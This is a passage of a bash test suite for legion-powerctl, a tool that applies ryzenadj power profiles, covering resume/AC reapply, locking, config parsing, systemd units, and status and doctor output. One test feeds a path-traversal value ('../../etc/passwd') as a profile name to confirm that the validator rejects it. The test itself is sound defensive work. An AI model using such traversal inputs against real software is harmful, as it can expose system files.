        "$out" 'an event without systemctl did not call the boot service state unknown'
    assert_event_changed_nothing "$before" 'no systemctl'
}

case_apply_event_applies_the_boot_profile_and_records_the_trigger() {
    local out event rc
    for event in resume ac; do
        set_reapply_on resume,ac quiet
        : > "$LOG"
        out="$(run_cli apply --event "$event" 2>&1)"
        assert_contains "Reapply after $event: profile 'quiet'" "$out" "the $event reapply did not name the boot profile"
        assert_contains "Profile 'quiet' applied successfully." "$out" "the $event reapply did not finish"
        refute_contains 'Boot apply' "$out" "the $event reapply called itself a boot apply"
        assert_file_contains 'ryzenadj --stapm-limit=45000' "$LOG" "the $event reapply never reached the hardware"
        assert_file_contains "TRIGGER=$event" "$STATE/last-apply.env" "the $event reapply did not record its trigger"
        assert_file_contains 'PROFILE=quiet' "$STATE/last-apply.env" "the $event reapply recorded another profile"
    done

    : > "$LOG"
    out="$(run_cli apply --event resume --dry-run 2>&1)"
    assert_contains "Reapply after resume: profile 'quiet'" "$out" 'the dry run of a reapply did not name the boot profile'
    assert_contains 'DRY RUN' "$out" 'the dry run of a reapply did not preview'
    assert_eq '' "$(<"$LOG")" 'the dry run of a reapply ran a helper'

    run_cli apply --boot >/dev/null
    assert_file_contains 'TRIGGER=boot' "$STATE/last-apply.env" 'a boot apply did not record TRIGGER=boot'
    run_cli apply balanced-plus >/dev/null 2>&1
    assert_file_contains 'TRIGGER=manual' "$STATE/last-apply.env" 'a named apply did not record TRIGGER=manual'
    run_cli apply --boot >/dev/null
    run_cli configure quiet --stapm 44 --apply >/dev/null
    assert_file_contains 'TRIGGER=manual' "$STATE/last-apply.env" 'configure --apply did not record TRIGGER=manual'
    local -a LEGION_TEST_ENV=(LEGION_FAKE_RYZENADJ_TCTL=95)
    rc=0
    run_cli apply --event ac >/dev/null 2>&1 || rc=$?
    assert_eq '1' "$rc" 'a reapply whose limits did not take still exited 0'
    assert_file_contains 'RESULT=partial' "$STATE/last-apply.env" 'a failed reapply was recorded as complete'
    assert_file_contains 'TRIGGER=ac' "$STATE/last-apply.env" 'a failed reapply lost its trigger'

    LEGION_TEST_ENV=()
    cp "$ROOT_DIR/profiles/balanced.conf" "$PROFILES/balanced.conf"
    printf 'REAPPLY_ON=resume\n' > "$ETC/config.conf"
    rc=0
    out="$(run_cli apply --event resume 2>&1)" || rc=$?
    assert_eq '1' "$rc" 'a reapply with no ACTIVE_PROFILE did not fail loudly like the boot apply'
    assert_contains 'sets no ACTIVE_PROFILE' "$out" 'a reapply did not take the boot fallback'
    assert_file_contains 'PROFILE=balanced' "$STATE/last-apply.env" 'a reapply with no ACTIVE_PROFILE left the limits unheld'
}

case_apply_event_waits_for_the_lock_and_nothing_else_does() {
    local lock_fd out rc=0 start elapsed holder pid
    set_reapply_on resume,ac quiet
    hold_power_lock_file
    exec {lock_fd}>> "$STATE/power-v2.lock"
    flock -n "$lock_fd"
    : > "$LOG"
    out="$(exec {lock_fd}>&-; LEGION_POWERCTL_EVENT_LOCK_WAIT_S=1 run_cli apply --event resume 2>&1)" || rc=$?
    assert_eq '1' "$rc" 'a reapply ran while the lock stayed held past its wait'
    assert_contains 'Another power operation still held the lock after 1 s; the reapply after resume did not run.' \
        "$out" 'a reapply that gave up on the lock did not say so'
    assert_eq '' "$(<"$LOG")" 'a reapply that never got the lock ran a helper'

    rc=0
    out="$(exec {lock_fd}>&-; LEGION_POWERCTL_EVENT_LOCK_WAIT_S=x run_cli apply --event resume 2>&1)" || rc=$?
    assert_eq '1' "$rc" 'a reapply took a lock wait that is not whole seconds'
    assert_contains "LEGION_POWERCTL_EVENT_LOCK_WAIT_S must be whole seconds (got 'x')." "$out" \
        'a lock wait that is not whole seconds was refused for another reason'
    assert_eq '' "$(<"$LOG")" 'a reapply with a bad lock wait ran a helper'

    rc=0
    start="$(date +%s%N)"
    out="$(exec {lock_fd}>&-; LEGION_POWERCTL_EVENT_LOCK_WAIT_S=10 run_cli apply quiet 2>&1)" || rc=$?
    elapsed=$(( ($(date +%s%N) - start) / 1000000 ))
    assert_eq '1' "$rc" 'a plain apply did not refuse the held lock'
    assert_contains 'Another power operation is already running' "$out" 'a plain apply started waiting for the lock'
    (( elapsed < 5000 )) || assert_eq 'under 5000 ms' "$elapsed ms" 'a plain apply waited for the lock'
    flock -u "$lock_fd"
    exec {lock_fd}>&-

    holder="$FAKE_ROOT_DIR/holder.held"
    # shellcheck disable=SC2016
    flock -n "$STATE/power-v2.lock" bash -c ': > "$1"; sleep 1' _ "$holder" &
    pid=$!
    for _ in $(seq 100); do [[ -e "$holder" ]] && break; sleep 0.05; done
    [[ -e "$holder" ]] || assert_eq 'held' 'never' 'the background holder never took the lock'
    rc=0
    out="$(LEGION_POWERCTL_EVENT_LOCK_WAIT_S=10 run_cli apply --event ac 2>&1)" || rc=$?
    wait "$pid" || true
    assert_eq '0' "$rc" "a reapply did not wait out a holder that let go within the wait: $out"
    assert_file_contains 'TRIGGER=ac' "$STATE/last-apply.env" 'the reapply that waited did not apply'
}

case_apply_event_rereads_the_gate_and_boot_profile_under_the_lock() {
    local slow marker select_out select_pid select_rc=0 out rc=0 before holder pid
    set_reapply_on resume,ac balanced-plus
    slow="$FAKE_ROOT_DIR/slow-ryzenadj"
    marker="$FAKE_ROOT_DIR/select.holds-lock"
    select_out="$FAKE_ROOT_DIR/select.out"
    # shellcheck disable=SC2016
    printf '#!/usr/bin/env bash\nif [[ ! -e %q ]]; then : > %q; sleep 2; fi\nexec %q "$@"\n' \
        "$marker" "$marker" "$FAKEBIN/ryzenadj" > "$slow"
    chmod +x "$slow"
    LEGION_TEST_RYZENADJ_BIN="$slow" run_cli select quiet --apply > "$select_out" 2>&1 &
    select_pid=$!
    for _ in $(seq 100); do [[ -e "$marker" ]] && break; sleep 0.05; done
    [[ -e "$marker" ]] || assert_eq 'held' 'never' 'select --apply never reached its apply'
    local -a LEGION_TEST_ENV=(LEGION_POWERCTL_EVENT_LOCK_WAIT_S=10)
    out="$(run_cli apply --event ac 2>&1)" || rc=$?
    wait "$select_pid" || select_rc=$?
    assert_eq '0' "$select_rc" "the slow select --apply failed: $(<"$select_out")"
    assert_eq '0' "$rc" "a reapply that waited out a select failed: $out"
    assert_contains "Reapply after ac: profile 'quiet'" "$out" \
        'a reapply that waited out a select applied the boot profile it read before the select'
    assert_file_contains 'PROFILE=quiet' "$STATE/last-apply.env" 'a reapply after a select recorded the old boot profile'
    assert_file_contains 'TRIGGER=ac' "$STATE/last-apply.env" 'the reapply that waited out a select did not apply'
    assert_file_contains 'ACTIVE_PROFILE=quiet' "$ETC/config.conf" 'the select did not commit its boot profile'

    before="$(<"$STATE/last-apply.env")"
    holder="$FAKE_ROOT_DIR/opt-out.held"
    # shellcheck disable=SC2016
    flock -n "$STATE/power-v2.lock" bash -c ': > "$1"; sleep 1; printf "ACTIVE_PROFILE=quiet\nREAPPLY_ON=resume\n" > "$2"' \
        _ "$holder" "$ETC/config.conf" &
    pid=$!
    for _ in $(seq 100); do [[ -e "$holder" ]] && break; sleep 0.05; done
    [[ -e "$holder" ]] || assert_eq 'held' 'never' 'the background holder never took the lock'
    : > "$LOG"
    rc=0
    out="$(run_cli apply --event ac 2>&1)" || rc=$?
    wait "$pid" || true
    assert_eq '0' "$rc" "a reapply whose event was turned off while it waited failed: $out"
    assert_eq "Reapply after ac is off: REAPPLY_ON in $ETC/config.conf does not name it. Nothing was applied." \
        "$out" 'a reapply did not read REAPPLY_ON again once it held the lock'
    assert_event_changed_nothing "$before" 'an event turned off while it waited for the lock'
}

case_reapply_on_parse_errors_none_and_whitespace() {
    local value
    printf 'ACTIVE_PROFILE=quiet\nREAPPLY_ON=lid\n' > "$ETC/config.conf"
    assert_contains "config.conf:2: REAPPLY_ON must be resume, ac, resume,ac or none (got 'lid')" \
        "$(run_cli list 2>&1 || true)" 'an unknown REAPPLY_ON token was accepted'
    for value in 'none,resume' 'resume,' ',ac' 'resume,,ac' 'Resume' 'none,none'; do
        printf 'ACTIVE_PROFILE=quiet\nREAPPLY_ON=%s\n' "$value" > "$ETC/config.conf"
        assert_contains "REAPPLY_ON must be resume, ac, resume,ac or none (got '$value')" \
            "$(run_cli list 2>&1 || true)" "REAPPLY_ON=$value was accepted"
    done
    printf 'ACTIVE_PROFILE=quiet\nREAPPLY_ON=ac\n# x\nREAPPLY_ON=resume\n' > "$ETC/config.conf"
    assert_contains "config.conf:4: duplicate key 'REAPPLY_ON' (first set on line 2)" \
        "$(run_cli list 2>&1 || true)" 'a duplicate REAPPLY_ON was accepted'

    for value in '  ac , resume  ' 'resume,ac' 'ac,resume,ac'; do
        printf 'ACTIVE_PROFILE=quiet\nREAPPLY_ON=%s\n' "$value" > "$ETC/config.conf"
        assert_contains 'Reapply on:      resume, ac' "$(run_cli status)" "REAPPLY_ON='$value' was not read as resume, ac"
    done
    printf 'ACTIVE_PROFILE=quiet\nREAPPLY_ON= resume , resume\n' > "$ETC/config.conf"
    assert_eq 'Reapply on:      resume' "$(run_cli status | grep '^Reapply on:')" 'a repeated token did not collapse'
    for value in none '' '  none '; do
        printf 'ACTIVE_PROFILE=quiet\nREAPPLY_ON=%s\n' "$value" > "$ETC/config.conf"
        assert_contains 'Reapply on:      off' "$(run_cli status)" "REAPPLY_ON='$value' was not read as off"
    done
}

case_enable_reapply_on_writes_the_list_and_enables_only_the_resume_unit() {
    local spec list stored verb out rc shown
    for spec in 'resume,ac|resume,ac|enable' 'ac,resume|resume,ac|enable' ' ac |ac|disable' 'resume|resume|enable' 'none||disable'; do
        IFS='|' read -r list stored verb <<<"$spec"
        printf '# kept\nACTIVE_PROFILE=balanced-plus\n' > "$ETC/config.conf"
        : > "$LOG"
        rc=0
        out="$(run_cli enable --reapply-on "$list" 2>/dev/null)" || rc=$?
        assert_eq '0' "$rc" "enable --reapply-on '$list' failed: $out"
        assert_eq 'legion-powerctl.service is enabled and the active profile was applied.' "$(tail -n1 <<<"$out")" \
            "enable --reapply-on '$list' did not end on the confirmed line the GUI reads"
        shown="${stored:-off}"
        assert_contains "Reapply after firmware events: ${shown//,/, }." "$out" \
            "enable --reapply-on '$list' did not say what reapplies"
        if [[ -n "$stored" ]]; then
            assert_eq "$(printf '# kept\nACTIVE_PROFILE=balanced-plus\nREAPPLY_ON=%s' "$stored")" "$(<"$ETC/config.conf")" \
                "enable --reapply-on '$list' did not store REAPPLY_ON=$stored beside the kept lines"
        else
            assert_eq "$(printf '# kept\nACTIVE_PROFILE=balanced-plus')" "$(<"$ETC/config.conf")" \
                "enable --reapply-on '$list' left a REAPPLY_ON line"
        fi
        assert_eq "systemctl $verb legion-powerctl-reapply@resume.service" "$(grep reapply@ "$LOG")" \
            "enable --reapply-on '$list' did not $verb exactly the resume unit"
        assert_match "$(<"$LOG")" '*restart legion-powerctl.service*reapply@resume*' \
            "enable --reapply-on '$list' changed the reapply unit before the boot service was confirmed"
        refute_contains 'reapply@ac' "$(<"$LOG")" "enable --reapply-on '$list' touched the ac unit"
    done
    run_cli enable --reapply-on resume >/dev/null 2>&1
    assert_doctor_line OK Reapply 'after resume' "$(run_cli doctor)" \
        'the resume unit enable --reapply-on turned on does not satisfy doctor'

    cp "$ROOT_DIR/profiles/balanced.conf" "$PROFILES/balanced.conf"
    run_cli apply balanced >/dev/null 2>&1
    rm -f "$ETC/config.conf"
    run_cli enable --reapply-on none >/dev/null 2>&1
    [[ ! -e "$ETC/config.conf" ]] || assert_eq 'absent' 'present' 'enable --reapply-on none created config.conf'
    run_cli enable --reapply-on resume >/dev/null 2>&1
    assert_eq "$(printf '# Active profile selected by legion-powerctl\nACTIVE_PROFILE=balanced\nREAPPLY_ON=resume')" \
        "$(<"$ETC/config.conf")" 'enable --reapply-on without config.conf did not keep the balanced boot profile'
}

case_a_refused_or_failed_enable_leaves_config_byte_identical() {
    local before out rc spec knob
    printf '# kept\nACTIVE_PROFILE=balanced-plus\n  REAPPLY_ON = ac\n' > "$ETC/config.conf"
    before="$(md5sum < "$ETC/config.conf")"
    for spec in "lid|--reapply-on takes resume, ac, resume,ac or none; got 'lid'." \
                "none,ac|--reapply-on takes resume, ac, resume,ac or none; got 'none,ac'." \
                "|--reapply-on needs a value: resume, ac, resume,ac or none." \
                " |--reapply-on needs a value: resume, ac, resume,ac or none."; do
        : > "$LOG"
        rc=0
        out="$(run_cli enable --reapply-on "${spec%%|*}" 2>&1)" || rc=$?
        assert_eq '1' "$rc" "enable --reapply-on '${spec%%|*}' was accepted"
        assert_contains "${spec#*|}" "$out" "enable --reapply-on '${spec%%|*}' was refused for another reason"
        refute_contains 'Doctor result' "$out" "enable --reapply-on '${spec%%|*}' ran doctor before refusing"
        assert_eq '' "$(<"$LOG")" "enable --reapply-on '${spec%%|*}' ran systemctl"
        assert_eq "$before" "$(md5sum < "$ETC/config.conf")" "enable --reapply-on '${spec%%|*}' changed config.conf"
    done
    out="$(run_cli enable --reapply-on 2>&1 || true)"
    assert_contains '--reapply-on needs a value' "$out" 'a trailing --reapply-on was not refused'

    for knob in LEGION_FAKE_RESTART_FAILS=1 LEGION_FAKE_RYZENADJ_TCTL=95 LEGION_FAKE_SERVICE_ACTIVE=failed \
                LEGION_FAKE_REAPPLY_UNIT_FAILS=1; do
        local -a LEGION_TEST_ENV=("$knob")
        : > "$LOG"
        rc=0
        out="$(run_cli enable --reapply-on resume,ac 2>&1)" || rc=$?
        assert_eq '1' "$rc" "enable --reapply-on succeeded with $knob"
        assert_eq "$before" "$(md5sum < "$ETC/config.conf")" "a failed enable ($knob) changed config.conf"
        refute_contains 'Reapply after firmware events' "$out" "a failed enable ($knob) reported a reapply change"
        [[ ! -e "$UNITS/legion-powerctl-reapply@resume.service" ]] || \
            assert_eq 'disabled' 'enabled' "a failed enable ($knob) left the resume unit enabled"
    done
    assert_contains 'Could not enable legion-powerctl-reapply@resume.service; REAPPLY_ON was not changed.' "$out" \
        'a failed unit enable did not say REAPPLY_ON was kept'
    LEGION_TEST_ENV=()

    local lock_fd
    hold_power_lock_file
    exec {lock_fd}>> "$STATE/power-v2.lock"
    flock -n "$lock_fd"
    : > "$LOG"
    rc=0
    out="$(exec {lock_fd}>&-; run_cli enable --reapply-on resume,ac 2>&1)" || rc=$?
    flock -u "$lock_fd"
    exec {lock_fd}>&-
    assert_eq '1' "$rc" 'enable --reapply-on changed reapply while another power operation held the lock'
    assert_contains 'Another power operation is already running' "$out" 'enable --reapply-on waited for or ignored the lock'
    assert_eq "$before" "$(md5sum < "$ETC/config.conf")" 'enable --reapply-on under a held lock changed config.conf'
    refute_contains 'reapply@' "$(<"$LOG")" 'enable --reapply-on under a held lock touched the resume unit'

    printf 'vendor_id\t: GenuineIntel\n' > "$CPUINFO"
    : > "$LOG"
    assert_fails 'enable ran past a doctor refusal' run_cli enable --reapply-on resume,ac
    assert_eq "$before" "$(md5sum < "$ETC/config.conf")" 'a doctor refusal changed config.conf'
    assert_eq '' "$(<"$LOG")" 'a doctor refusal still ran systemctl'
}

case_plain_enable_keeps_reapply_on_and_makes_no_reapply_call() {
    local before flag
    printf 'ACTIVE_PROFILE=balanced-plus\n# note\nREAPPLY_ON=ac,resume\n' > "$ETC/config.conf"
    before="$(md5sum < "$ETC/config.conf")"
    for flag in '' --force; do
        : > "$LOG"
        run_cli enable ${flag:+"$flag"} >/dev/null 2>&1
        assert_eq "$before" "$(md5sum < "$ETC/config.conf")" "enable $flag rewrote config.conf"
        refute_contains 'reapply' "$(<"$LOG")" "enable $flag made a reapply unit call"
        assert_file_contains 'systemctl enable legion-powerctl.service' "$LOG" "enable $flag did not enable the boot service"
    done
}

case_disable_turns_reapply_off_and_leaves_an_unopted_config_alone() {
    local out rc before
    run_cli enable --reapply-on resume,ac >/dev/null 2>&1
    printf '# kept comment\n' >> "$ETC/config.conf"
    before="$(grep -v '^REAPPLY_ON=' "$ETC/config.conf")"
    : > "$LOG"
    out="$(run_cli disable 2>/dev/null)"
    assert_eq "$(printf '%s\n' 'systemctl disable --now legion-powerctl.service' 'systemctl disable legion-powerctl-reapply@resume.service')" \
        "$(<"$LOG")" 'disable did not disable the boot service first and the resume unit after'
    assert_eq "$before" "$(<"$ETC/config.conf")" 'disable did not remove exactly the REAPPLY_ON line'
    assert_contains 'Reapply after firmware events: off.' "$out" 'disable did not say reapply is off'
    assert_eq 'legion-powerctl.service is disabled. Existing SMU settings remain until firmware changes them or the machine reboots.' \
        "$(tail -n1 <<<"$out")" 'disable no longer ends on its own success line'
    [[ ! -e "$UNITS/legion-powerctl-reapply@resume.service" ]] || assert_eq 'disabled' 'enabled' 'the resume unit stayed enabled'

    before="$(md5sum < "$ETC/config.conf")"
    : > "$LOG"
    out="$(run_cli disable 2>&1)"
    assert_eq 'systemctl disable --now legion-powerctl.service' "$(<"$LOG")" 'disable with reapply off made a reapply call'
    assert_eq "$before" "$(md5sum < "$ETC/config.conf")" 'disable with reapply off rewrote config.conf'
    refute_contains 'Reapply after' "$out" 'disable with reapply off talked about reapply'

    run_cli enable --reapply-on resume >/dev/null 2>&1
    local -a LEGION_TEST_ENV=(LEGION_FAKE_REAPPLY_UNIT_FAILS=1)
    rc=0
    out="$(run_cli disable 2>&1)" || rc=$?
    assert_eq '0' "$rc" "a failing resume unit disable failed disable: $out"
    assert_contains 'WARNING: Could not disable legion-powerctl-reapply@resume.service' "$out" \
        'a failing resume unit disable was not a warning'
    refute_contains 'REAPPLY_ON' "$(<"$ETC/config.conf")" 'a failing resume unit disable kept REAPPLY_ON'

    LEGION_TEST_ENV=()
    local lock_fd
    run_cli enable --reapply-on resume,ac >/dev/null 2>&1
    before="$(md5sum < "$ETC/config.conf")"
    hold_power_lock_file
    exec {lock_fd}>> "$STATE/power-v2.lock"
    flock -n "$lock_fd"
    : > "$LOG"
    rc=0
    out="$(exec {lock_fd}>&-; run_cli disable 2>&1)" || rc=$?
    flock -u "$lock_fd"
    exec {lock_fd}>&-
    assert_eq '1' "$rc" 'disable cleared REAPPLY_ON while another power operation held the lock'
    assert_contains "legion-powerctl.service is disabled, so no further event reapplies, but another power operation is running, so REAPPLY_ON was kept in $ETC/config.conf. Run 'sudo legion-powerctl disable' again when it finishes." \
        "$out" 'disable under a held lock did not say the service is off and REAPPLY_ON was kept'
    assert_eq "$before" "$(md5sum < "$ETC/config.conf")" 'disable under a held lock changed config.conf'
    assert_eq "$(printf '%s\n' 'systemctl disable --now legion-powerctl.service' 'systemctl disable legion-powerctl-reapply@resume.service')" \
        "$(<"$LOG")" 'disable under a held lock did not still disable both units first'

    printf 'ACTIVE_PROFILE=quiet\nREAPPLY_ON=lid\n' > "$ETC/config.conf"
    rc=0
    run_cli disable >/dev/null 2>&1 || rc=$?
    assert_eq '0' "$rc" 'a broken REAPPLY_ON blocked disable'
    assert_eq 'ACTIVE_PROFILE=quiet' "$(<"$ETC/config.conf")" 'disable did not clear a broken REAPPLY_ON'
}

case_select_keeps_reapply_on_and_drops_an_invalid_one() {
    local out rc=0
    printf 'ACTIVE_PROFILE=balanced-plus\n# dropped as before\nREAPPLY_ON = ac,resume\n' > "$ETC/config.conf"
    run_cli select quiet >/dev/null
    assert_eq "$(printf '# Active profile selected by legion-powerctl\nACTIVE_PROFILE=quiet\nREAPPLY_ON=resume,ac')" \
        "$(<"$ETC/config.conf")" 'select did not keep REAPPLY_ON after ACTIVE_PROFILE'
    run_cli select balanced-plus --apply >/dev/null 2>&1
    assert_file_contains 'REAPPLY_ON=resume,ac' "$ETC/config.conf" 'select --apply lost REAPPLY_ON'

    printf 'ACTIVE_PROFILE=balanced-plus\nREAPPLY_ON=lid\n' > "$ETC/config.conf"
    out="$(run_cli select quiet 2>&1)" || rc=$?
    assert_eq '0' "$rc" "a broken REAPPLY_ON blocked select: $out"
    assert_contains "WARNING: Dropped the invalid REAPPLY_ON value 'lid' from $ETC/config.conf; reapply after firmware events is off." \
        "$out" 'select did not say it dropped the broken REAPPLY_ON'
    assert_eq "$(printf '# Active profile selected by legion-powerctl\nACTIVE_PROFILE=quiet')" "$(<"$ETC/config.conf")" \
        'select did not repair the broken config.conf'
}

case_status_reports_reapply_on_and_the_last_trigger() {
    local text json
    text="$(run_cli status)"
    assert_eq 'Reapply on:      off' "$(grep -A1 '^Boot service:' <<<"$text" | tail -n1)" \
        'status has no Reapply on line right after the boot service'
    json="$(run_cli status --json)"
    assert_contains '"service":{"enabled":"enabled","active":"active"},"reapply_on":[],"last_apply":' "$json" \
        'status --json has no empty reapply_on right after service'

    set_reapply_on ac,resume
    run_cli apply --boot >/dev/null 2>&1
    text="$(run_cli status)"
    assert_eq 'Reapply on:      resume, ac' "$(grep -A1 '^Boot service:' <<<"$text" | tail -n1)" \
        'status did not list the reapply events'
    assert_contains '  TRIGGER=boot' "$text" 'status did not show the trigger of the last apply'
    json="$(run_cli status --json)"
    python3 -c '
import json, sys
doc = json.loads(sys.argv[1])
assert doc["schema_version"] == 1, doc["schema_version"]
assert doc["reapply_on"] == ["resume", "ac"], doc["reapply_on"]
assert doc["last_apply"]["trigger"] == "boot", doc["last_apply"]
assert list(doc).index("reapply_on") == list(doc).index("service") + 1, list(doc)
' "$json" || assert_eq 'reapply_on and last_apply.trigger' 'something else' 'status --json misreported reapply'

    local -a LEGION_TEST_ENV=(LEGION_POWERCTL_SYSTEMCTL_BIN="$FAKEBIN/no-such-systemctl")
    assert_eq 'Reapply on:      resume, ac' "$(run_cli status | grep -A1 '^Boot service:' | tail -n1)" \
        'status without systemctl lost the Reapply on line'
    assert_contains '"service":null,"reapply_on":["resume","ac"],' "$(run_cli status --json)" \
        'status --json without systemctl lost reapply_on'
}

case_doctor_reports_reapply_and_never_fails_on_it() {
    local report baseline rc
    report="$(run_cli doctor)"
    baseline="$(sed -n 's/^Doctor result: 0 failure(s), \([0-9]*\) warning(s)\.$/\1/p' <<<"$report")"
    [[ -n "$baseline" ]] || assert_eq 'a passing doctor' 'none' 'the default doctor did not pass'
    assert_doctor_line OK Reapply 'off' "$report" 'doctor did not report reapply off'
    assert_eq 'systemd Reapply' "$(sed -n 's/^\(OK\|WARN\|FAIL\) *\([^ ]*\) .*/\2/p' <<<"$report" | tail -n2 | tr '\n' ' ' | sed 's/ $//')" \
        'the Reapply row is not the last row, after systemd'

    set_reapply_on resume,ac
    rc=0
    report="$(run_cli doctor)" || rc=$?
    assert_eq '0' "$rc" 'reapply state failed doctor'
    assert_doctor_line WARN Reapply \
        "REAPPLY_ON names resume, but legion-powerctl-reapply@resume.service is not enabled; run 'sudo legion-powerctl enable --reapply-on resume,ac'" \
        "$report" 'doctor did not warn that the resume unit is not enabled'
    assert_contains "Doctor result: 0 failure(s), $(( baseline + 1 )) warning(s)." "$report" 'the reapply warning was not one warning'

    local -a LEGION_TEST_ENV=(LEGION_POWERCTL_UDEV_RULE="$FAKE_ROOT_DIR/no-such.rules")
    report="$(run_cli doctor)"
    assert_doctor_line WARN Reapply \
        "not enabled; run 'sudo legion-powerctl enable --reapply-on resume,ac'; REAPPLY_ON names ac, but $FAKE_ROOT_DIR/no-such.rules is missing; reinstall legion-powerctl" \
        "$report" 'doctor did not join both reapply warnings in one row'
    assert_contains "Doctor result: 0 failure(s), $(( baseline + 1 )) warning(s)." "$report" 'two reapply problems were not one warning'

    LEGION_TEST_ENV=()
    run_cli enable --reapply-on resume,ac >/dev/null 2>&1
    report="$(run_cli doctor)"
    assert_doctor_line OK Reapply 'after resume, ac' "$report" 'a healthy reapply was not OK'
    assert_contains "Doctor result: 0 failure(s), $baseline warning(s)." "$report" 'a healthy reapply added a warning'

    set_reapply_on resume
    rm -f "${UNITS:?}/legion-powerctl-reapply@resume.service"
    LEGION_TEST_ENV=(LEGION_POWERCTL_SYSTEMCTL_BIN="$FAKEBIN/no-such-systemctl")
    assert_doctor_line OK Reapply 'after resume' "$(run_cli doctor || true)" \
        'doctor judged the resume unit without a systemctl to ask'
}

case_the_reapply_unit_argv_runs_the_event_path() {
    local exec_start argv out
    exec_start="$(sed -n 's/^ExecStart=//p' "$ROOT_DIR/systemd/legion-powerctl-reapply@.service")"
    assert_eq '/usr/bin/legion-powerctl apply --event %i' "$exec_start" \
        'the reapply unit no longer runs apply --event %i; this case is testing the wrong argv'
    exec_start="${exec_start//%i/resume}"
    read -r -a argv <<<"${exec_start#/usr/bin/legion-powerctl }"

    set_reapply_on resume quiet
    : > "$LOG"
    out="$(run_cli "${argv[@]}")"
    assert_contains "Reapply after resume: profile 'quiet'" "$out" 'the unit argv did not reapply the boot profile'
    assert_contains "Profile 'quiet' applied successfully" "$out" 'the unit argv apply did not complete'
    assert_file_contains 'TRIGGER=resume' "$STATE/last-apply.env" 'the unit argv did not record its trigger'
    assert_file_contains 'ryzenadj --stapm-limit=45000' "$LOG" 'the unit argv never reached the hardware'
}

run_case case_apply_event_refuses_a_bad_argv_and_changes_nothing \
    'apply --event refuses a missing or unknown event, a profile and --boot, and changes nothing'
run_case case_apply_event_does_nothing_unless_reapply_on_names_it \
    'apply --event exits 0 without the lock or a helper unless REAPPLY_ON names the event'
run_case case_apply_event_skips_while_the_boot_service_is_not_enabled \
    'apply --event exits 0 and applies nothing while the boot service is disabled or masked'
run_case case_apply_event_applies_the_boot_profile_and_records_the_trigger \
    'apply --event applies the boot profile through the boot path and records TRIGGER'
run_case case_apply_event_waits_for_the_lock_and_nothing_else_does \
    'apply --event waits for the lock, gives up after its wait, and every other apply still fails fast'
run_case case_apply_event_rereads_the_gate_and_boot_profile_under_the_lock \
    'apply --event reads REAPPLY_ON and the boot profile again once it holds the lock'
run_case case_reapply_on_parse_errors_none_and_whitespace \
    'REAPPLY_ON is parsed strictly, trims spaces, collapses repeats and reads none or empty as off'
run_case case_enable_reapply_on_writes_the_list_and_enables_only_the_resume_unit \
    'enable --reapply-on stores the list, enables only the resume unit and ends on the confirmed line'
run_case case_a_refused_or_failed_enable_leaves_config_byte_identical \
    'a refused or failed enable --reapply-on leaves config.conf byte-identical'
run_case case_plain_enable_keeps_reapply_on_and_makes_no_reapply_call \
    'a plain enable keeps REAPPLY_ON and makes no reapply unit call'
run_case case_disable_turns_reapply_off_and_leaves_an_unopted_config_alone \
    'disable turns reapply off, warns on a failed unit disable, and leaves an unopted config alone'
run_case case_select_keeps_reapply_on_and_drops_an_invalid_one \
    'select keeps a valid REAPPLY_ON and drops an invalid one with a warning'
run_case case_status_reports_reapply_on_and_the_last_trigger \
    'status and status --json report REAPPLY_ON and the trigger of the last apply'
run_case case_doctor_reports_reapply_and_never_fails_on_it \
    'doctor reports reapply in one row, warns on a missing unit or rule, and never fails on it'
run_case case_the_reapply_unit_argv_runs_the_event_path \
    'the reapply unit argv, for the resume instance, reapplies the boot profile'

set_power_source_config() {
    local line
    : > "$ETC/config.conf"
    for line in "$@"; do
        printf '%s\n' "$line" >> "$ETC/config.conf"
    done
}

set_ac_online() {
    printf '%s\n' "$1" > "$POWER_SUPPLY/ADP0/online"
}

case_power_source_keys_parse_strictly_and_empty_means_unset() {
    local key out json
    for key in AC_PROFILE BATTERY_PROFILE; do
        set_power_source_config ACTIVE_PROFILE=balanced-plus "$key=quiet" '# x' "$key=quiet"
        assert_contains "config.conf:4: duplicate key '$key' (first set on line 2)" \
            "$(run_cli list 2>&1 || true)" "a duplicate $key was accepted"
        set_power_source_config ACTIVE_PROFILE=balanced-plus "$key=../../etc/passwd"
        assert_contains "config.conf: invalid $key '../../etc/passwd'" \
            "$(run_cli list 2>&1 || true)" "a traversing $key was accepted"
        assert_fails "apply --boot ran with an invalid $key" run_cli apply --boot
    done

    set_power_source_config ACTIVE_PROFILE=balanced-plus 'AC_PROFILE=' ' BATTERY_PROFILE =   '
    out="$(run_cli apply --boot 2>&1)"
    refute_contains 'On AC' "$out" 'an empty AC_PROFILE counted as set'
    assert_file_contains 'PROFILE=balanced-plus' "$STATE/last-apply.env" 'empty keys changed the boot profile'
    refute_contains 'On AC:' "$(run_cli status)" 'status printed per-source lines for empty keys'
    json="$(run_cli status --json)"
    assert_contains '"boot":{"power_source":"ac","ac_profile":null,"battery_profile":null,"profile":"balanced-plus"}' \
        "$json" 'empty keys were not null in status --json'
}

case_power_source_boot_apply_on_ac_picks_ac_profile() {
    local out
    set_power_source_config ACTIVE_PROFILE=balanced-plus AC_PROFILE=quiet BATTERY_PROFILE=balanced-plus REAPPLY_ON=ac
    : > "$LOG"
    out="$(run_cli apply --boot 2>&1)"
    assert_eq "On AC power: applying AC_PROFILE 'quiet'." "$(head -n1 <<<"$out")" \
        'the boot apply did not say it took AC_PROFILE first'
    assert_contains "Boot apply: profile 'quiet'" "$out" 'the boot apply named another profile'
    assert_file_contains 'PROFILE=quiet' "$STATE/last-apply.env" 'the boot apply on AC did not record AC_PROFILE'
    assert_file_contains 'ryzenadj --stapm-limit=45000' "$LOG" 'the boot apply on AC did not apply AC_PROFILE'

    run_cli apply balanced-plus >/dev/null 2>&1
    out="$(run_cli apply --event ac 2>&1)"
    assert_contains "On AC power: applying AC_PROFILE 'quiet'." "$out" 'the ac reapply did not pick by power source'
    assert_contains "Reapply after ac: profile 'quiet'" "$out" 'the ac reapply named another profile'
    assert_file_contains 'TRIGGER=ac' "$STATE/last-apply.env" 'the ac reapply did not run'
    assert_file_contains 'PROFILE=quiet' "$STATE/last-apply.env" 'the ac reapply did not record AC_PROFILE'
}

case_power_source_on_battery_picks_battery_profile() {
    local out
    set_power_source_config ACTIVE_PROFILE=balanced-plus AC_PROFILE=balanced-plus BATTERY_PROFILE=quiet
    set_ac_online 0
    out="$(run_cli apply --boot 2>&1)"
    assert_eq "On battery: applying BATTERY_PROFILE 'quiet'." "$(head -n1 <<<"$out")" \
        'the boot apply on battery did not say it took BATTERY_PROFILE'
    assert_file_contains 'PROFILE=quiet' "$STATE/last-apply.env" 'the boot apply on battery did not record BATTERY_PROFILE'

    local supply
    local -a parts
